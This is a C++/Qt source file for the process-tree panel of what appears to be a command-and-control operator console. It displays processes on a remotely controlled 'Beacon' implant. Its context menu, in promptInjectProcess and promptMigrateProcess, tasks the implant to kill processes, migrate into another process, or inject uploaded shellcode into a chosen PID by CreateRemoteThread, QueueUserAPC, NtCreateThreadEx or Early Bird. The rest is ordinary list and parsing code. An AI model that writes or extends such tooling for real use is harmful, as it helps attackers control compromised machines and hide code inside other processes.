#include "ui/workspaces/process_tree_workspace.h"

#include "core/app_state.h"
#include "net/transport_iface.h"
#include "ui/theme/theme_tokens.h"

#include <QAbstractItemView>
#include <QComboBox>
#include <QDialog>
#include <QDialogButtonBox>
#include <QFile>
#include <QFileDialog>
#include <QFormLayout>
#include <QFrame>
#include <QHBoxLayout>
#include <QHash>
#include <QHeaderView>
#include <QInputDialog>
#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QJsonParseError>
#include <QLabel>
#include <QLineEdit>
#include <QMenu>
#include <QMessageBox>
#include <QPlainTextEdit>
#include <QPointer>
#include <QPushButton>
#include <QRegularExpression>
#include <QSortFilterProxyModel>
#include <QStandardItem>
#include <QStandardItemModel>
#include <QToolButton>
#include <QTreeView>
#include <QUrl>
#include <QUrlQuery>
#include <QVBoxLayout>
#include <functional>

namespace zshell::ui {
namespace {

QByteArray encodeFormUrlParams(const QList<QPair<QString, QString>>& fields) {
    QUrlQuery q;
    for (const auto& pair : fields) {
        q.addQueryItem(pair.first, pair.second);
    }
    QByteArray encoded = q.toString(QUrl::FullyEncoded).toUtf8();
    encoded.replace("+", "%2B");
    return encoded;
}

QString formatHttpError(int status, const QString& err) {
    if (!err.isEmpty()) {
        return err;
    }
    return QObject::tr("HTTP %1").arg(status);
}

QString normalizeHeaderToken(QString value) {
    value = value.trimmed().toLower();
    QString out;
    out.reserve(value.size());
    for (const QChar ch : value) {
        if (ch.isLetterOrNumber() || ch == QLatin1Char('_')) {
            out.append(ch);
        }
    }
    return out;
}

bool isAllDigits(const QString& s) {
    const QString t = s.trimmed();
    if (t.isEmpty()) {
        return false;
    }
    for (const QChar ch : t) {
        if (!ch.isDigit()) {
            return false;
        }
    }
    return true;
}

QList<QStandardItem*> makeProcessRowItems(const core::ProcessNode& node) {
    auto* pidItem = new QStandardItem(QString::number(node.pid));
    pidItem->setData(node.pid, ProcessTreeWorkspace::PidRole);
    pidItem->setData(node.ppid, ProcessTreeWorkspace::PpidRole);
    pidItem->setData(node.path, ProcessTreeWorkspace::PathRole);
    pidItem->setFont(theme::Tokens::monoFont(9.0));

    auto* ppidItem = new QStandardItem(QString::number(node.ppid));
    ppidItem->setFont(theme::Tokens::monoFont(9.0));

    auto* nameItem = new QStandardItem(node.name);
    QFont nameFont = theme::Tokens::uiFont(9.5);
    nameFont.setWeight(QFont::Medium);
    nameItem->setFont(nameFont);

    auto* userItem = new QStandardItem(node.user.isEmpty() ? QStringLiteral("-") : node.user);
    auto* archItem = new QStandardItem(node.arch.isEmpty() ? QStringLiteral("-") : node.arch);
    archItem->setFont(theme::Tokens::monoFont(9.0));

    auto* pathItem = new QStandardItem(node.path.isEmpty() ? QStringLiteral("-") : node.path);
    pathItem->setFont(theme::Tokens::monoFont(9.0));

    QList<QStandardItem*> row{pidItem, ppidItem, nameItem, userItem, archItem, pathItem};
    for (QStandardItem* item : row) {
        item->setEditable(false);
    }
    return row;
}

bool isTerminalErrorStatus(const QString& status) {
    const QString lower = status.trimmed().toLower();
    return lower == QLatin1String("failed") ||
           lower == QLatin1String("error") ||
           lower == QLatin1String("timeout") ||
           lower == QLatin1String("cancelled") ||
           lower == QLatin1String("canceled");
}

bool isTerminalSuccessStatus(const QString& status) {
    const QString lower = status.trimmed().toLower();
    return lower == QLatin1String("completed") ||
           lower == QLatin1String("success") ||
           lower == QLatin1String("succeeded");
}

} // namespace

ProcessTreeWorkspace::ProcessTreeWorkspace(const core::Beacon& beacon,
                                           core::AppState* state,
                                           net::TransportIface* api,
                                           QWidget* parent)
    : QWidget(parent),
      m_beacon(beacon),
      m_state(state),
      m_api(api) {
    setProperty("surface", QStringLiteral("canvas"));
    setMinimumHeight(260);

    setupUi();

    if (m_state) {
        connect(m_state, &core::AppState::taskUpdated,
                this, &ProcessTreeWorkspace::onTaskUpdated);
    }

    if (m_api && !m_beacon.id.isEmpty()) {
        refreshTree();
    }
}

void ProcessTreeWorkspace::setupUi() {
    auto* rootLayout = new QVBoxLayout(this);
    rootLayout->setContentsMargins(16, 12, 16, 14);
    rootLayout->setSpacing(10);

    // Toolbar
    auto* toolbar = new QFrame(this);
    toolbar->setObjectName(QStringLiteral("processToolbarCard"));
    toolbar->setProperty("panel", QStringLiteral("surface"));
    auto* tbLayout = new QHBoxLayout(toolbar);
    tbLayout->setContentsMargins(12, 8, 12, 8);
    tbLayout->setSpacing(8);

    m_searchEdit = new QLineEdit(toolbar);
    m_searchEdit->setObjectName(QStringLiteral("processSearchEdit"));
    m_searchEdit->setPlaceholderText(tr("搜索 PID、进程名、用户或路径..."));
    m_searchEdit->setClearButtonEnabled(true);
    m_searchEdit->setFixedHeight(30);
    m_searchEdit->setMinimumWidth(180);
    connect(m_searchEdit, &QLineEdit::textChanged,
            this, &ProcessTreeWorkspace::onSearchTextChanged);
    tbLayout->addWidget(m_searchEdit, 1);

    m_metaLabel = new QLabel(tr("快照: 未加载"), toolbar);
    m_metaLabel->setObjectName(QStringLiteral("processMetaLabel"));
    m_metaLabel->setProperty("role", QStringLiteral("muted"));
    m_metaLabel->setFont(theme::Tokens::monoFont(8.5));
    tbLayout->addWidget(m_metaLabel);

    m_refreshBtn = new QPushButton(tr("刷新"), toolbar);
    m_refreshBtn->setObjectName(QStringLiteral("processRefreshBtn"));
    m_refreshBtn->setFixedHeight(30);
    connect(m_refreshBtn, &QPushButton::clicked, this, &ProcessTreeWorkspace::refreshTree);
    tbLayout->addWidget(m_refreshBtn);

    m_collectBtn = new QPushButton(tr("采集进程树"), toolbar);
    m_collectBtn->setObjectName(QStringLiteral("processCollectBtn"));
    m_collectBtn->setProperty("variant", QStringLiteral("primary"));
    m_collectBtn->setFixedHeight(30);
    connect(m_collectBtn, &QPushButton::clicked, this, &ProcessTreeWorkspace::collectProcessTree);
    tbLayout->addWidget(m_collectBtn);

    rootLayout->addWidget(toolbar);

    // Dismissible error banner
    m_errorBanner = new QFrame(this);
    m_errorBanner->setObjectName(QStringLiteral("processErrorBanner"));
    m_errorBanner->setProperty("role", QStringLiteral("errorBanner"));
    auto* errLayout = new QHBoxLayout(m_errorBanner);
    errLayout->setContentsMargins(12, 8, 10, 8);
    errLayout->setSpacing(8);
    m_errorLabel = new QLabel(m_errorBanner);
    m_errorLabel->setObjectName(QStringLiteral("processErrorLabel"));
    m_errorLabel->setProperty("role", QStringLiteral("error"));
    m_errorLabel->setWordWrap(true);
    errLayout->addWidget(m_errorLabel, 1);
    auto* errCloseBtn = new QToolButton(m_errorBanner);
    errCloseBtn->setText(tr("关闭"));
    errCloseBtn->setProperty("role", QStringLiteral("errorLink"));
    connect(errCloseBtn, &QToolButton::clicked, this, &ProcessTreeWorkspace::clearErrorBanner);
    errLayout->addWidget(errCloseBtn);
    m_errorBanner->hide();
    rootLayout->addWidget(m_errorBanner);

    // Model + Proxy + TreeView
    m_model = buildProcessTreeModel({}, this);
    m_proxy = new QSortFilterProxyModel(this);
    m_proxy->setSourceModel(m_model);
    m_proxy->setRecursiveFilteringEnabled(true);
    m_proxy->setFilterCaseSensitivity(Qt::CaseInsensitive);
    m_proxy->setFilterKeyColumn(-1);

    m_treeView = new QTreeView(this);
    m_treeView->setObjectName(QStringLiteral("processTreeView"));
    m_treeView->setModel(m_proxy);
    m_treeView->setUniformRowHeights(true);
    m_treeView->setAlternatingRowColors(true);
    m_treeView->setSelectionBehavior(QAbstractItemView::SelectRows);
    m_treeView->setSelectionMode(QAbstractItemView::SingleSelection);
    m_treeView->setEditTriggers(QAbstractItemView::NoEditTriggers);
    m_treeView->setContextMenuPolicy(Qt::CustomContextMenu);
    m_treeView->header()->setMinimumSectionSize(60);
    m_treeView->header()->setStretchLastSection(true);
    m_treeView->header()->setSectionResizeMode(ColPid, QHeaderView::Interactive);
    m_treeView->header()->setSectionResizeMode(ColPpid, QHeaderView::Interactive);
    m_treeView->header()->setSectionResizeMode(ColName, QHeaderView::Interactive);
    m_treeView->header()->setSectionResizeMode(ColUser, QHeaderView::Interactive);
    m_treeView->header()->setSectionResizeMode(ColArch, QHeaderView::Interactive);
    m_treeView->header()->resizeSection(ColPid, 76);
    m_treeView->header()->resizeSection(ColPpid, 76);
    m_treeView->header()->resizeSection(ColName, 210);
    m_treeView->header()->resizeSection(ColUser, 145);
    m_treeView->header()->resizeSection(ColArch, 72);

    connect(m_treeView, &QTreeView::customContextMenuRequested,
            this, &ProcessTreeWorkspace::onContextMenuRequested);

    rootLayout->addWidget(m_treeView, 1);
}

QStandardItemModel* ProcessTreeWorkspace::buildProcessTreeModel(const QList<core::ProcessNode>& nodes,
                                                                QObject* parent) {
    auto* model = new QStandardItemModel(parent);
    model->setHorizontalHeaderLabels({
        tr("PID"),
        tr("PPID"),
        tr("进程名"),
        tr("用户"),
        tr("架构"),
        tr("路径"),
    });

    const qsizetype n = nodes.size();
    if (n == 0) {
        return model;
    }

    QHash<int, qsizetype> indexByPid;
    indexByPid.reserve(n);
    for (qsizetype i = 0; i < n; ++i) {
        const int pid = nodes.at(i).pid;
        if (pid > 0 && !indexByPid.contains(pid)) {
            indexByPid.insert(pid, i);
        }
    }

    QList<qsizetype> parentIndex(n, -1);
    QList<QList<qsizetype>> children(n);
    for (qsizetype i = 0; i < n; ++i) {
        const core::ProcessNode& node = nodes.at(i);
        const bool isPrimary = (node.pid > 0 && indexByPid.value(node.pid, -1) == i);
        if (isPrimary && node.ppid > 0 && node.ppid != node.pid) {
            const qsizetype pIdx = indexByPid.value(node.ppid, -1);
            if (pIdx >= 0 && pIdx != i) {
                parentIndex[i] = pIdx;
                children[pIdx].append(i);
            }
        }
    }

    QList<bool> visited(n, false);
    std::function<void(qsizetype, QStandardItem*)> attach = [&](qsizetype idx, QStandardItem* parentItem) {
        if (visited.at(idx)) {
            return;
        }
        visited[idx] = true;
        const QList<QStandardItem*> rowItems = makeProcessRowItems(nodes.at(idx));
        parentItem->appendRow(rowItems);
        QStandardItem* firstCol = rowItems.first();
        for (const qsizetype childIdx : children.at(idx)) {
            if (!visited.at(childIdx)) {
                attach(childIdx, firstCol);
            }
        }
    };

    // Pass 1: attach natural roots (no parent, missing PPID, or self-loop).
    for (qsizetype i = 0; i < n; ++i) {
        if (parentIndex.at(i) == -1) {
            attach(i, model->invisibleRootItem());
        }
    }

    // Pass 2: break any remaining multi-node cycles by promoting the first unvisited node to root.
    for (qsizetype i = 0; i < n; ++i) {
        if (!visited.at(i)) {
            attach(i, model->invisibleRootItem());
        }
    }

    return model;
}

QList<core::ProcessNode> ProcessTreeWorkspace::parseProcessText(const QString& text) {
    QList<core::ProcessNode> out;
    const QString trimmed = text.trimmed();
    if (trimmed.isEmpty()) {
        return out;
    }

    if (trimmed.startsWith(QLatin1Char('[')) || trimmed.startsWith(QLatin1Char('{'))) {
        QJsonParseError err{};
        const QJsonDocument doc = QJsonDocument::fromJson(trimmed.toUtf8(), &err);
        if (err.error == QJsonParseError::NoError) {
            QJsonArray arr;
            if (doc.isArray()) {
                arr = doc.array();
            } else if (doc.isObject()) {
                const QJsonObject obj = doc.object();
                if (obj.value(QStringLiteral("processes")).isArray()) {
                    arr = obj.value(QStringLiteral("processes")).toArray();
                }
            }
            for (const QJsonValue& item : arr) {
                if (item.isObject()) {
                    out.append(core::ProcessNode::fromJson(item.toObject()));
                }
            }
            if (!out.isEmpty()) {
                return out;
            }
        }
    }

    const QStringList lines = trimmed.split(QRegularExpression(QStringLiteral("\\r?\\n")), Qt::SkipEmptyParts);
    if (lines.isEmpty()) {
        return out;
    }

    // TSV detection (supports both Go tree TSV and C-implant ps TSV, with or without header)
    int headerIdx = -1;
    QHash<QString, int> headerMap;
    bool hasTabs = false;
    for (int i = 0; i < lines.size(); ++i) {
        if (!lines.at(i).contains(QLatin1Char('\t'))) {
            continue;
        }
        hasTabs = true;
        const QStringList parts = lines.at(i).split(QLatin1Char('\t'));
        QHash<QString, int> candidate;
        for (int c = 0; c < parts.size(); ++c) {
            candidate.insert(normalizeHeaderToken(parts.at(c)), c);
        }
        const bool hasPid = candidate.contains(QStringLiteral("pid")) ||
                            candidate.contains(QStringLiteral("processid")) ||
                            candidate.contains(QStringLiteral("id"));
        const bool hasName = candidate.contains(QStringLiteral("name")) ||
                             candidate.contains(QStringLiteral("processname")) ||
                             candidate.contains(QStringLiteral("image")) ||
                             candidate.contains(QStringLiteral("imagename")) ||
                             candidate.contains(QStringLiteral("comm")) ||
                             candidate.contains(QStringLiteral("command")) ||
                             candidate.contains(QStringLiteral("cmdline"));
        if (hasPid && hasName) {
            headerIdx = i;
            headerMap = candidate;
            break;
        }
    }

    if (hasTabs) {
        auto colFor = [&headerMap](std::initializer_list<const char*> keys) -> int {
            for (const char* k : keys) {
                const int idx = headerMap.value(QString::fromLatin1(k), -1);
                if (idx >= 0) {
                    return idx;
                }
            }
            return -1;
        };

        const int pidCol = colFor({"pid", "processid", "id"});
        const int ppidCol = colFor({"ppid", "parentprocessid", "parentpid"});
        const int userCol = colFor({"user", "username", "owner", "uid"});
        const int nameCol = colFor({"name", "processname", "image", "imagename", "comm", "exe"});
        const int archCol = colFor({"arch"});
        const int pathCol = colFor({"path", "exe", "command", "cmdline", "commandline"});

        for (int i = headerIdx + 1; i < lines.size(); ++i) {
            const QString line = lines.at(i);
            if (!line.contains(QLatin1Char('\t'))) {
                continue;
            }
            const QStringList parts = line.split(QLatin1Char('\t'));
            if (parts.size() < 2) {
                continue;
            }

            core::ProcessNode node;
            if (headerIdx >= 0 && pidCol >= 0 && pidCol < parts.size() && isAllDigits(parts.at(pidCol))) {
                node.pid = parts.at(pidCol).trimmed().toInt();
                if (ppidCol >= 0 && ppidCol < parts.size() && isAllDigits(parts.at(ppidCol))) {
                    node.ppid = parts.at(ppidCol).trimmed().toInt();
                }
                if (userCol >= 0 && userCol < parts.size()) {
                    node.user = parts.at(userCol).trimmed();
                }
                if (nameCol >= 0 && nameCol < parts.size()) {
                    node.name = parts.at(nameCol).trimmed();
                }
                if (archCol >= 0 && archCol < parts.size()) {
                    node.arch = parts.at(archCol).trimmed();
                }
                if (pathCol >= 0 && pathCol < parts.size()) {
                    node.path = parts.at(pathCol).trimmed();
                }
            } else {
                // Headerless TSV: PID\tPPID\tUSER\tNAME or PID\tPPID\tNAME
                if (!isAllDigits(parts.at(0))) {
                    continue;
                }
                node.pid = parts.at(0).trimmed().toInt();
                if (parts.size() >= 2 && isAllDigits(parts.at(1))) {
                    node.ppid = parts.at(1).trimmed().toInt();
                }
                if (parts.size() >= 4) {
                    node.user = parts.at(2).trimmed();
                    node.name = parts.at(3).trimmed();
                    if (parts.size() >= 5) {
                        node.arch = parts.at(4).trimmed();
                    }
                    if (parts.size() >= 6) {
                        node.path = parts.at(5).trimmed();
                    }
                } else if (parts.size() == 3) {
                    node.name = parts.at(2).trimmed();
                } else {
                    node.name = parts.at(1).trimmed();
                }
            }

            if (node.name.isEmpty() && !node.path.isEmpty()) {
                node.name = node.path;
            }
            if (!node.name.isEmpty()) {
                out.append(node);
            }
        }
        return out;
    }

    // Whitespace fallback (ps / generic table)
    for (const QString& line : lines) {
        const QStringList tokens = line.trimmed().split(QRegularExpression(QStringLiteral("\\s+")), Qt::SkipEmptyParts);
        if (tokens.size() < 2) {
            continue;
        }
        int pidPos = -1;
        for (int i = 0; i < tokens.size(); ++i) {
            if (isAllDigits(tokens.at(i))) {
                pidPos = i;
                break;
            }
        }
        if (pidPos < 0 || pidPos + 1 >= tokens.size()) {
            continue;
        }
        core::ProcessNode node;
        node.pid = tokens.at(pidPos).toInt();
        int namePos = pidPos + 1;
        if (namePos + 1 < tokens.size() && isAllDigits(tokens.at(namePos))) {
            node.ppid = tokens.at(namePos).toInt();
            ++namePos;
        }
        node.name = tokens.at(namePos);
        if (namePos + 1 < tokens.size()) {
            node.path = tokens.mid(namePos).join(QLatin1Char(' '));
        }
        out.append(node);
    }

    return out;
}

QList<core::ProcessNode> ProcessTreeWorkspace::parseProcessResponse(const QByteArray& body,
                                                                    QString* metaTextOut) {
    QJsonParseError err{};
    const QJsonDocument doc = QJsonDocument::fromJson(body, &err);
    if (err.error != QJsonParseError::NoError || doc.isNull()) {
        return parseProcessText(QString::fromUtf8(body));
    }

    if (doc.isArray()) {
        QList<core::ProcessNode> out;
        for (const QJsonValue& item : doc.array()) {
            if (item.isObject()) {
                out.append(core::ProcessNode::fromJson(item.toObject()));
            }
        }
        return out;
    }

    if (doc.isObject()) {
        const QJsonObject root = doc.object();
        const QJsonObject payload = root.value(QStringLiteral("data")).isObject()
            ? root.value(QStringLiteral("data")).toObject()
            : root;

        if (metaTextOut) {
            const QString source = payload.value(QStringLiteral("source")).toString();
            const QString collectedAt = payload.value(QStringLiteral("collected_at")).toString();
            if (!collectedAt.isEmpty() && !source.isEmpty()) {
                *metaTextOut = tr("来源: %1 · %2").arg(source, collectedAt);
            } else if (!collectedAt.isEmpty()) {
                *metaTextOut = tr("快照时间: %1").arg(collectedAt);
            } else if (!source.isEmpty()) {
                *metaTextOut = tr("来源: %1").arg(source);
            }
        }

        const QJsonValue procVal = payload.value(QStringLiteral("processes"));
        if (procVal.isArray()) {
            QList<core::ProcessNode> out;
            for (const QJsonValue& item : procVal.toArray()) {
                if (item.isObject()) {
                    out.append(core::ProcessNode::fromJson(item.toObject()));
                }
            }
            return out;
        }
        if (procVal.isString()) {
            return parseProcessText(procVal.toString());
        }
    }

    return parseProcessText(QString::fromUtf8(body));
}

void ProcessTreeWorkspace::setProcessNodes(const QList<core::ProcessNode>& nodes) {
    QList<int> savedWidths;
    if (m_treeView && m_treeView->header() && m_treeView->header()->count() >= 5) {
        savedWidths = {
            m_treeView->header()->sectionSize(ColPid),
            m_treeView->header()->sectionSize(ColPpid),
            m_treeView->header()->sectionSize(ColName),
            m_treeView->header()->sectionSize(ColUser),
            m_treeView->header()->sectionSize(ColArch),
        };
    }

    QStandardItemModel* nextModel = buildProcessTreeModel(nodes, this);
    QStandardItemModel* oldModel = m_model;
    m_model = nextModel;
    if (m_proxy) {
        m_proxy->setSourceModel(m_model);
    }
    if (oldModel) {
        oldModel->deleteLater();
    }
    if (m_treeView) {
        auto* hdr = m_treeView->header();
        hdr->setMinimumSectionSize(60);
        hdr->setStretchLastSection(true);
        const int defaults[5] = {76, 76, 210, 145, 72};
        for (int c = 0; c < 5; ++c) {
            hdr->setSectionResizeMode(c, QHeaderView::Interactive);
            const int w = (c < savedWidths.size() && savedWidths.at(c) >= 60)
                              ? savedWidths.at(c)
                              : defaults[c];
            hdr->resizeSection(c, w);
        }
        m_treeView->expandAll();
    }
}

void ProcessTreeWorkspace::showErrorBanner(const QString& message) {
    if (!m_errorBanner || !m_errorLabel) {
        return;
    }
    m_errorLabel->setText(message);
    m_errorBanner->show();
}

void ProcessTreeWorkspace::clearErrorBanner() {
    if (m_errorBanner) {
        m_errorBanner->hide();
    }
    if (m_errorLabel) {
        m_errorLabel->clear();
    }
}

void ProcessTreeWorkspace::refreshTree() {
    if (!m_api || m_beacon.id.isEmpty()) {
        return;
    }
    const quint64 refreshGen = ++m_refreshGeneration;
    clearErrorBanner();
    QPointer<ProcessTreeWorkspace> guard(this);
    m_api->get(
        QStringLiteral("/api/agents/%1/process-tree").arg(QString::fromLatin1(QUrl::toPercentEncoding(m_beacon.id))),
        [guard, refreshGen](const QByteArray& body, int status, const QString& err) {
            if (!guard || refreshGen != guard->m_refreshGeneration) {
                return;
            }
            if (!err.isEmpty() || status < 200 || status >= 300) {
                guard->showErrorBanner(tr("获取进程树失败: %1").arg(formatHttpError(status, err)));
                return;
            }
            QString metaText;
            const QList<core::ProcessNode> nodes = parseProcessResponse(body, &metaText);
            guard->setProcessNodes(nodes);
            if (guard->m_metaLabel) {
                guard->m_metaLabel->setText(
                    metaText.isEmpty() ? tr("共 %1 个进程").arg(nodes.size()) : metaText);
            }
        });
}

void ProcessTreeWorkspace::collectProcessTree() {
    if (!m_api || m_beacon.id.isEmpty()) {
        return;
    }
    clearErrorBanner();
    QPointer<ProcessTreeWorkspace> guard(this);
    m_api->postJson(
        QStringLiteral("/api/agents/%1/processes").arg(QString::fromLatin1(QUrl::toPercentEncoding(m_beacon.id))),
        QJsonObject{},
        [guard](const QByteArray& body, int status, const QString& err) {
            if (!guard) {
                return;
            }
            if (!err.isEmpty() || status < 200 || status >= 300) {
                guard->showErrorBanner(tr("下发进程采集任务失败: %1").arg(formatHttpError(status, err)));
                return;
            }
            const QJsonDocument doc = QJsonDocument::fromJson(body);
            const QJsonObject root = doc.isObject() ? doc.object() : QJsonObject{};
            const QJsonObject data = root.value(QStringLiteral("data")).isObject()
                ? root.value(QStringLiteral("data")).toObject()
                : root;
            if (data.value(QStringLiteral("throttled")).toBool()) {
                guard->refreshTree();
            } else if (guard->m_metaLabel) {
                guard->m_metaLabel->setText(tr("已下发进程树采集任务，等待 Beacon 回传..."));
            }
        });
}

void ProcessTreeWorkspace::onSearchTextChanged(const QString& text) {
    if (!m_proxy) {
        return;
    }
    m_proxy->setFilterFixedString(text.trimmed());
    if (m_treeView) {
        m_treeView->expandAll();
    }
}

int ProcessTreeWorkspace::selectedPid(QString* nameOut, QString* pathOut) const {
    if (!m_treeView || !m_proxy || !m_model) {
        return 0;
    }
    const QModelIndex proxyIdx = m_treeView->currentIndex();
    if (!proxyIdx.isValid()) {
        return 0;
    }
    const QModelIndex srcIdx = m_proxy->mapToSource(proxyIdx);
    const QModelIndex pidIdx = srcIdx.sibling(srcIdx.row(), ColPid);
    const int pid = pidIdx.data(PidRole).toInt();
    if (nameOut) {
        *nameOut = srcIdx.sibling(srcIdx.row(), ColName).data(Qt::DisplayRole).toString();
    }
    if (pathOut) {
        *pathOut = pidIdx.data(PathRole).toString();
    }
    return pid;
}

void ProcessTreeWorkspace::onContextMenuRequested(const QPoint& pos) {
    const QModelIndex idx = m_treeView->indexAt(pos);
    if (!idx.isValid()) {
        return;
    }
    m_treeView->setCurrentIndex(idx);

    QString procName;
    QString procPath;
    const int pid = selectedPid(&procName, &procPath);
    if (pid <= 0) {
        return;
    }

    QMenu menu(this);
    QAction* killAct = menu.addAction(tr("终止进程"));
    QAction* migrateAct = menu.addAction(tr("迁移到此进程"));
    QAction* injectAct = menu.addAction(tr("注入"));

    QPointer<ProcessTreeWorkspace> self(this);
    QAction* chosen = menu.exec(m_treeView->viewport()->mapToGlobal(pos));
    if (!self || !chosen) {
        return;
    }
    if (chosen == killAct) {
        killProcess(pid, procName);
    } else if (chosen == migrateAct) {
        promptMigrateProcess(pid, procPath);
    } else if (chosen == injectAct) {
        promptInjectProcess(pid, procName);
    }
}

void ProcessTreeWorkspace::killProcess(int pid, const QString& name) {
    if (!m_api || m_beacon.id.isEmpty()) {
        return;
    }
    const QMessageBox::StandardButton ans = QMessageBox::question(
        this,
        tr("确认终止进程"),
        tr("确定要终止进程 %1 (PID %2) 吗？").arg(name, QString::number(pid)),
        QMessageBox::Yes | QMessageBox::No,
        QMessageBox::No);
    if (ans != QMessageBox::Yes) {
        return;
    }

    clearErrorBanner();
    QPointer<ProcessTreeWorkspace> guard(this);
    m_api->postRaw(
        QStringLiteral("/agents/%1/killproc").arg(QString::fromLatin1(QUrl::toPercentEncoding(m_beacon.id))),
        encodeFormUrlParams({{QStringLiteral("target"), QString::number(pid)}}),
        QStringLiteral("application/x-www-form-urlencoded"),
        [guard, pid](const QByteArray&, int status, const QString& err) {
            if (!guard) {
                return;
            }
            if (!err.isEmpty() || status < 200 || status >= 300) {
                guard->showErrorBanner(tr("终止进程 %1 失败: %2").arg(pid).arg(formatHttpError(status, err)));
                return;
            }
            if (guard->m_metaLabel) {
                guard->m_metaLabel->setText(tr("已下发终止进程 PID %1 任务").arg(pid));
            }
        });
}

void ProcessTreeWorkspace::promptMigrateProcess(int pid, const QString& defaultPath) {
    if (!m_api || m_beacon.id.isEmpty()) {
        return;
    }
    bool ok = false;
    const QString path = QInputDialog::getText(
        this,
        tr("进程迁移 (目标参考 PID %1)").arg(pid),
        tr("目标可执行路径 (留空由 Implant 使用默认路径):"),
        QLineEdit::Normal,
        defaultPath,
        &ok);
    if (!ok) {
        return;
    }

    clearErrorBanner();
    QPointer<ProcessTreeWorkspace> guard(this);
    m_api->postRaw(
        QStringLiteral("/agents/%1/migrate").arg(QString::fromLatin1(QUrl::toPercentEncoding(m_beacon.id))),
        encodeFormUrlParams({{QStringLiteral("path"), path.trimmed()}}),
        QStringLiteral("application/x-www-form-urlencoded"),
        [guard](const QByteArray&, int status, const QString& err) {
            if (!guard) {
                return;
            }
            if (!err.isEmpty() || status < 200 || status >= 300) {
                guard->showErrorBanner(tr("迁移请求失败: %1").arg(formatHttpError(status, err)));
                return;
            }
            if (guard->m_metaLabel) {
                guard->m_metaLabel->setText(tr("已下发进程迁移任务"));
            }
        });
}

void ProcessTreeWorkspace::promptInjectProcess(int pid, const QString& name) {
    if (!m_api || m_beacon.id.isEmpty()) {
        return;
    }

    QDialog dlg(this);
    dlg.setWindowTitle(tr("注入 Shellcode · %1 (PID %2)").arg(name, QString::number(pid)));
    dlg.resize(520, 320);

    auto* layout = new QVBoxLayout(&dlg);
    auto* form = new QFormLayout();

    auto* techCombo = new QComboBox(&dlg);
    techCombo->addItems({
        QStringLiteral("createremotethread"),
        QStringLiteral("queueuserapc"),
        QStringLiteral("ntcreatethreadex"),
        QStringLiteral("earlybird"),
    });
    techCombo->setEditable(true);
    form->addRow(tr("注入技术:"), techCombo);

    auto* scEdit = new QPlainTextEdit(&dlg);
    scEdit->setFont(theme::Tokens::monoFont(9.0));
    scEdit->setPlaceholderText(tr("粘贴 Base64 编码的 Shellcode，或点击下方按钮加载 .bin 文件..."));
    form->addRow(tr("Shellcode (Base64):"), scEdit);

    auto* loadFileBtn = new QPushButton(tr("从本地文件读取 (.bin)"), &dlg);
    connect(loadFileBtn, &QPushButton::clicked, &dlg, [&dlg, scEdit]() {
        const QString filePath = QFileDialog::getOpenFileName(
            &dlg,
            tr("选择 Shellcode 文件"),
            QString(),
            tr("二进制文件 (*.bin *.raw);;所有文件 (*)"));
        if (filePath.isEmpty()) {
            return;
        }
        QFile f(filePath);
        if (!f.open(QIODevice::ReadOnly)) {
            QMessageBox::warning(&dlg, tr("读取失败"), f.errorString());
            return;
        }
        constexpr qint64 kMaxShellcodeRead = 10 * 1024 * 1024;
        if (f.size() > kMaxShellcodeRead) {
            QMessageBox::warning(&dlg, tr("文件过大"), tr("Shellcode 文件超过 10 MB 上限"));
            return;
        }
        scEdit->setPlainText(QString::fromLatin1(f.readAll().toBase64()));
    });
    form->addRow(QString(), loadFileBtn);

    layout->addLayout(form, 1);

    auto* buttons = new QDialogButtonBox(QDialogButtonBox::Ok | QDialogButtonBox::Cancel, &dlg);
    connect(buttons, &QDialogButtonBox::accepted, &dlg, &QDialog::accept);
    connect(buttons, &QDialogButtonBox::rejected, &dlg, &QDialog::reject);
    layout->addWidget(buttons);

    if (dlg.exec() != QDialog::Accepted) {
        return;
    }

    const QString tech = techCombo->currentText().trimmed();
    const QString b64 = scEdit->toPlainText().simplified().remove(QLatin1Char(' '));
    if (b64.isEmpty()) {
        showErrorBanner(tr("注入失败: Shellcode 不能为空"));
        return;
    }

    clearErrorBanner();
    QPointer<ProcessTreeWorkspace> guard(this);
    m_api->postRaw(
        QStringLiteral("/agents/%1/inject").arg(QString::fromLatin1(QUrl::toPercentEncoding(m_beacon.id))),
        encodeFormUrlParams({
            {QStringLiteral("pid"), QString::number(pid)},
            {QStringLiteral("tech"), tech.isEmpty() ? QStringLiteral("createremotethread") : tech},
            {QStringLiteral("shellcode"), b64},
        }),
        QStringLiteral("application/x-www-form-urlencoded"),
        [guard, pid](const QByteArray&, int status, const QString& err) {
            if (!guard) {
                return;
            }
            if (!err.isEmpty() || status < 200 || status >= 300) {
                guard->showErrorBanner(tr("注入 PID %1 失败: %2").arg(pid).arg(formatHttpError(status, err)));
                return;
            }
            if (guard->m_metaLabel) {
                guard->m_metaLabel->setText(tr("已下发注入任务 (PID %1)").arg(pid));
            }
        });
}

void ProcessTreeWorkspace::onTaskUpdated(const core::Task& task) {
    if (task.beaconId != m_beacon.id) {
        return;
    }
    if (task.type != QLatin1String("process_tree") && task.type != QLatin1String("ps")) {
        return;
    }
    if (isTerminalErrorStatus(task.status)) {
        showErrorBanner(tr("进程采集失败: %1").arg(task.output.isEmpty() ? task.status : task.output));
        return;
    }
    if (isTerminalSuccessStatus(task.status) && !task.output.isEmpty()) {
        // Supersede any older in-flight GET /process-tree snapshot so stale
        // server data cannot overwrite fresher real-time task output.
        ++m_refreshGeneration;
        const QList<core::ProcessNode> nodes = parseProcessText(task.output);
        setProcessNodes(nodes);
        if (m_metaLabel) {
            m_metaLabel->setText(tr("实时更新 · 共 %1 个进程").arg(nodes.size()));
        }
    }
}

} // namespace zshell::ui
